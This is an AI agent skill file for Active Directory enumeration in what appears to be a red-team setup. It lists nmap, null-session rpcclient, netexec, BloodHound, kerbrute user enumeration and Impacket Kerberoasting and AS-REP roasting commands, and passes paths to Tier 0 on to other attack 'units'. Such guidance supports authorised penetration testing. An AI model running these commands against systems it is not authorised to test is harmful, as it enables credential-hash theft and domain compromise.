---
name: ad-enumeration
description: Use when enumerating Active Directory users, groups, computers, trusts, shares, and attack paths with or without credentials.
---

# AD Enumeration (2nd Platoon — Scout Unit)

## Unauthenticated
```bash
nmap -p 88,389,445,636,3268 <dc> -sV
enum4linux-ng -A <dc>
rpcclient -U '' -N <dc> -c 'enumdomusers'
```

## Authenticated
```bash
nxc smb <dc> -u user -p pass --users --groups --shares --sessions --loggedon-users
bloodhound-python -u user -p pass -d DOMAIN -ns <dc> -c All
ldapsearch -x -H ldap://<dc> -D 'user@domain' -w pass -b 'dc=domain,dc=local'
```

## Kerberos
```bash
kerbrute userenum -d DOMAIN --dc <dc> users.txt
GetUserSPNs.py DOMAIN/user:pass -dc-ip <dc> -request
GetNPUsers.py DOMAIN/ -usersfile users.txt -dc-ip <dc> -no-pass
```

## Output
- Users, groups, computers, OUs, trusts, GPOs, ACL edges.
- Kerberoastable/asrep-roastable accounts, unconstrained delegation.
- Paths to Tier 0. Feed to SpecOps/BlackOps with evidence.

## Rules
Lockout policy matters: check `nxc smb <dc> --pass-pol` before password attacks.
Keep request rates low.
